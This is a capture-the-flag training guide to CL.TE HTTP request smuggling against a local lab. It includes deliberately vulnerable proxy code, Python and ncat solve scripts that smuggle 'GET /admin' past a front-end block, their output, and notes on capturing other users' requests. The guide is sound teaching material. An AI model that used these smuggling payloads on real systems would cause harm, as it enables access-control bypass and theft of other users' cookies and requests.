# HTTP Request Smuggling

> **Category:** Web · Advanced · **Difficulty:** Advanced · **Lab demo:** `solves/s32_smuggling.py` (verified ✔ against a purpose-built CL.TE front/back pair, raw sockets)
> **Related:** [06 HTTP analysis](../../challenge-types/http-request-and-response-analysis/README.md) · [33 Cache poisoning](../../challenge-types/cache-poisoning/README.md)
> **Practice first:** exercise W32 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview
- **What:** A front-end (proxy, load balancer, CDN) and a back-end server **disagree about where one HTTP request ends and the next begins**. You send a request whose body, from the back-end's point of view, contains the beginning of a *second* request. That smuggled prefix is glued onto the next request on the shared connection.
- **Objective:** Bypass front-end access controls (blocked `/admin`), poison other users' responses, capture other users' requests.
- **Concepts:** HTTP/1.1 message framing (`Content-Length` vs `Transfer-Encoding: chunked`), connection reuse (keep-alive), desynchronisation.
- **Why organisers use it:** It's a deep protocol bug that requires raw-byte precision.
- **Difficulty:** Advanced.

## Recognition
- **Architecture hints:** "Our proxy blocks /admin", a description mentioning a load balancer, CDN, or custom proxy; `Via:` or `X-Cache` headers; *two different server banners* in different responses.
- **Descriptions:** "The admin panel is blocked at the edge", "Our custom reverse proxy is fast because it reuses connections".
- **Detection tells:** sending `Transfer-Encoding: chunked` together with `Content-Length` produces timeouts (one server waits for more data) or odd responses on the *next* request.

## Prerequisites
- **Essential: framing.**
  - `Content-Length: N`: the body is exactly N bytes.
  - `Transfer-Encoding: chunked`: the body is chunks `<hex size>\r\n<data>\r\n`, terminated by `0\r\n\r\n`.
  - RFC 7230: if both are present, TE wins. Not every implementation agrees, and the gap is the bug.
- **Variants:**
  - **CL.TE:** front uses Content-Length, back uses Transfer-Encoding (this demo).
  - **TE.CL:** front uses TE, back uses CL.
  - **TE.TE:** both support TE, but one can be confused by obfuscation (`Transfer-Encoding: xchunked`, `Transfer-Encoding : chunked`, duplicate headers).
  - **H2.CL / H2.TE:** HTTP/2 front-end downgrading to HTTP/1.1.
- **Helpful:** The front-end reuses back-end connections across clients, so a smuggled prefix affects the **next request on that connection**, which may be yours (bypass) or another user's (attack).

## Tools
| Tool | Use | Note |
|---|---|---|
| Raw sockets (Python), `nc`, `openssl s_client` | Exact bytes | high-level clients normalise or refuse conflicting headers |
| Burp Repeater | Turn **off** "Update Content-Length", show `\r\n` (the `\n` button) | HTTP/1 only for classic variants |
| Burp **HTTP Request Smuggler** extension | Detection & exploitation | BApp store |
| smuggler.py (defparam) | CLI detection | — |

### Scripts and automation
- **Raw send helper** (from the solve): open a socket, `sendall(raw_bytes)`, read headers, then read exactly `Content-Length` body bytes. Reuse it for any desync experiment.
- **CL.TE builder:**
  ```python
  def cl_te(smuggled: bytes, host=b"t"):
      body = b"0\r\n\r\n" + smuggled
      return (b"POST / HTTP/1.1\r\nHost: " + host + b"\r\nContent-Length: " + str(len(body)).encode()
              + b"\r\nTransfer-Encoding: chunked\r\n\r\n" + body)
  ```

## Solving workflow
1. **Fingerprint the chain:** headers from front and back, and which requests the front blocks (`/admin` → 403 from the proxy).
2. **Detect CL.TE with a timing probe:** `Content-Length` covering a short body that is an *incomplete* chunk. A TE back-end waits for more, so you see a timeout. (Or use the extension.)
3. **Build the attack request:**
   ```text
   POST / HTTP/1.1
   Host: t
   Content-Length: <len of everything below the blank line>
   Transfer-Encoding: chunked

   0

   GET /admin HTTP/1.1
   X-Ignore: 
   ```
   The front forwards the whole body (per CL). The back reads chunked, stops at `0\r\n\r\n`, and leaves `GET /admin…X-Ignore: ` in its buffer.
4. **Send a normal follow-up request** on the same front connection pool. Its first line becomes the value of `X-Ignore:`, so the back-end processes `GET /admin`.
5. **Read the response to your follow-up:** it's the admin response.
6. **TE.CL:** reverse the roles (`Content-Length` small enough to stop the back-end before the smuggled request, which is hidden inside a chunk).

## Worked example (verified in the local lab)
**Challenge (fictional):** *"Our in-house reverse proxy blocks `/admin` and keeps one fast keep-alive connection to the app server."* Front-end: `127.0.0.1:5003`.

**Vulnerable code** (front uses CL only and blocks `/admin`; back prefers TE; one shared upstream connection):
<!-- BEGIN lab-source services/smuggling.py:front_conn -->
_Vulnerable code: `challenges/web/scripts/lab/services/smuggling.py`_

```python
def front_conn(conn: socket.socket):
    buf = b""
    try:
        while True:
            parsed = read_head(buf)
            while parsed is None:
                data = conn.recv(65536)
                if not data:
                    return
                buf += data
                parsed = read_head(buf)
            lines, rest = parsed
            h = headers_of(lines)
            n = int(h.get("content-length", "0"))        # front-end uses CL only
            while len(rest) < n:
                rest += conn.recv(65536)
            body, buf = rest[:n], rest[n:]
            path = lines[0].split(" ")[1]
            if path.startswith("/admin"):
                msg = b"blocked by front-end\n"
                conn.sendall(b"HTTP/1.1 403 Forbidden\r\nContent-Length: %d\r\n\r\n%s" % (len(msg), msg))
                continue
            raw = ("\r\n".join(lines) + "\r\n\r\n").encode("latin-1") + body
            conn.sendall(upstream_roundtrip(raw))
    except (ConnectionError, OSError):
        return
```
<!-- END lab-source services/smuggling.py:front_conn -->

**Solve script:**
<!-- BEGIN demo-code s32 -->
_File: `challenges/web/scripts/lab/solves/s32_smuggling.py`_

```python
"""32 HTTP request smuggling (CL.TE). Raw sockets: tools like requests normalise headers
and would hide the bug."""
import socket
import time
from common import step, show, find_flag, done

FRONT = ("127.0.0.1", 5003)


def send(raw: bytes) -> str:
    s = socket.create_connection(FRONT)
    s.sendall(raw)
    s.settimeout(2)
    data = b""
    try:
        while True:
            chunk = s.recv(65536)
            if not chunk:
                break
            data += chunk
            if b"\r\n\r\n" in data:
                head, _, body = data.partition(b"\r\n\r\n")
                n = int([l for l in head.split(b"\r\n") if l.lower().startswith(b"content-length")][0].split(b":")[1])
                if len(body) >= n:
                    break
    except socket.timeout:
        pass
    s.close()
    return data.decode(errors="replace")


step("Direct request to /admin is blocked by the front-end")
show("GET /admin", send(b"GET /admin HTTP/1.1\r\nHost: lab\r\n\r\n"))

smuggled = b"GET /admin HTTP/1.1\r\nX-Ignore: "
body = b"0\r\n\r\n" + smuggled
attack = (b"POST / HTTP/1.1\r\nHost: lab\r\n"
          b"Content-Length: " + str(len(body)).encode() + b"\r\n"
          b"Transfer-Encoding: chunked\r\n\r\n" + body)
step("Attack request. Front-end reads Content-Length bytes (whole body);")
step("back-end reads chunked and stops at '0', leaving 'GET /admin...' queued")
print(attack.decode().replace("\r\n", "\\r\\n\n    "))
show("response 1", send(attack))
time.sleep(0.2)
step("Next request on the shared back-end connection is glued onto the smuggled prefix")
r = send(b"GET / HTTP/1.1\r\nHost: lab\r\n\r\n")
show("response 2", r)
done(find_flag(r))
```
<!-- END demo-code s32 -->

**Actual output:**
<!-- BEGIN demo-output s32 -->
```text
$ python3 solves/s32_smuggling.py
[*] Direct request to /admin is blocked by the front-end
    GET /admin: HTTP/1.1 403 Forbidden
Content-Length: 21

blocked by front-end
[*] Attack request. Front-end reads Content-Length bytes (whole body);
[*] back-end reads chunked and stops at '0', leaving 'GET /admin...' queued
POST / HTTP/1.1\r\n
    Host: lab\r\n
    Content-Length: 36\r\n
    Transfer-Encoding: chunked\r\n
    \r\n
    0\r\n
    \r\n
    GET /admin HTTP/1.1\r\n
    X-Ignore: 
    response 1: HTTP/1.1 200 OK
Content-Length: 21
Connection: keep-alive

you requested POST /
[*] Next request on the shared back-end connection is glued onto the smuggled prefix
    response 2: HTTP/1.1 200 OK
Content-Length: 53
Connection: keep-alive

admin panel: FLAG{front_and_back_disagree_on_length}
[+] FLAG: FLAG{front_and_back_disagree_on_length}
```
<!-- END demo-output s32 -->

**Interpretation:** `GET /admin` → 403 from the front-end. The attack POST had `Content-Length: 36`, covering `0\r\n\r\n` plus `GET /admin HTTP/1.1\r\nX-Ignore: `. Response 1 is the back-end answering the POST (it saw an empty chunked body). The leftover bytes waited in the back-end buffer. Our follow-up `GET /` was appended, making the back-end see `GET /admin` with header `X-Ignore: GET / HTTP/1.1`, and response 2 is the admin panel with the flag. The front-end never saw a request for `/admin`.

**Why it works:** Two parsers, two opinions about message length, one shared connection. The fix: reject requests that carry both CL and TE (or normalise them at the front), don't reuse back-end connections across clients, or use HTTP/2 end-to-end.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s32 -->
_File: `challenges/web/scripts/lab/solves/s32_smuggling.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 32 CL.TE request smuggling from a Kali terminal: hand-written raw requests with printf, sent with ncat.
# (Burp Repeater with "Update Content-Length" off is the GUI way; curl normalises headers, so it can't do this.)
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
F="127.0.0.1 5003"
printf 'GET /admin HTTP/1.1\r\nHost: lab\r\n\r\n' | ncat -i 2 $F 2>/dev/null | head -1 || true
body=$'0\r\n\r\nGET /admin HTTP/1.1\r\nX-Ignore: '
printf 'POST / HTTP/1.1\r\nHost: lab\r\nContent-Length: %d\r\nTransfer-Encoding: chunked\r\n\r\n%s' "${#body}" "$body" > /tmp/wk/w32.req
echo "[*] attack request (Content-Length ${#body} covers the smuggled prefix; the back-end stops at chunk 0):"
cat -A /tmp/wk/w32.req | sed 's/^/    /'
ncat -i 2 $F < /tmp/wk/w32.req 2>/dev/null | head -1 || true
sleep 0.3
printf 'GET / HTTP/1.1\r\nHost: lab\r\n\r\n' | ncat -i 2 $F 2>/dev/null | tee /tmp/wk/w32 | head -3 || true
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w32 | head -1)"
```
<!-- END demo-kali s32 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s32 -->
```text
$ bash solves/s32_smuggling.sh
HTTP/1.1 403 Forbidden
[*] attack request (Content-Length 36 covers the smuggled prefix; the back-end stops at chunk 0):
    POST / HTTP/1.1^M$
    Host: lab^M$
    Content-Length: 36^M$
    Transfer-Encoding: chunked^M$
    ^M$
    0^M$
    ^M$
    GET /admin HTTP/1.1^M$
    X-Ignore: HTTP/1.1 200 OK
HTTP/1.1 200 OK
Content-Length: 53
Connection: keep-alive
[+] FLAG: FLAG{front_and_back_disagree_on_length}
```
<!-- END demo-kali-output s32 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends
- **Using requests/curl:** they fix or reject conflicting headers. Use raw sockets or Burp with auto-CL off.
- **Wrong Content-Length:** count `\r\n` as 2 bytes. Compute it in code, never by hand.
- **Missing final `\r\n\r\n` after `0`:** the back-end keeps waiting (a timeout, which is useful for detection but breaks the exploit).
- **Follow-up on a different upstream connection:** real load balancers have pools, so send several follow-ups.
- **Your own smuggled prefix hits another player** on shared infrastructure. Be careful and quick, and prefer self-targeting variants.
- **Dead end:** no timing anomaly with CL.TE or TE.CL probes, and obfuscated TE has no effect. The chain probably normalises.

### Advanced techniques and variations
- **Capture other users' requests:** smuggle a `POST /comment` with a large Content-Length; the next user's request (with their cookies) becomes your comment's body.
- **Response queue poisoning:** desync so that responses are delivered to the wrong clients.
- **H2 downgrade attacks:** inject `transfer-encoding: chunked` or CRLF in HTTP/2 headers that the front-end rewrites into HTTP/1.1.
- **Client-side desync** (browser-powered): a single back-end that mis-handles `Content-Length` on some endpoints.

## Quick reference
| | |
|---|---|
| **Recognise** | proxy/LB in the story; front-end blocks a path; two server banners |
| **First 3 actions** | confirm front-end block · CL.TE timing probe · raw-socket attack + follow-up request |
| **Tools** | Python sockets, Burp (auto-CL off) + HTTP Request Smuggler, smuggler.py |
| **Key payload** | `CL: len(body)` + `TE: chunked` + `0\r\n\r\nGET /admin HTTP/1.1\r\nX-Ignore: ` |
| **Next steps** | TE.CL / TE obfuscation if CL.TE fails |
| **Pitfalls** | client normalisation, CL miscount, connection pools |
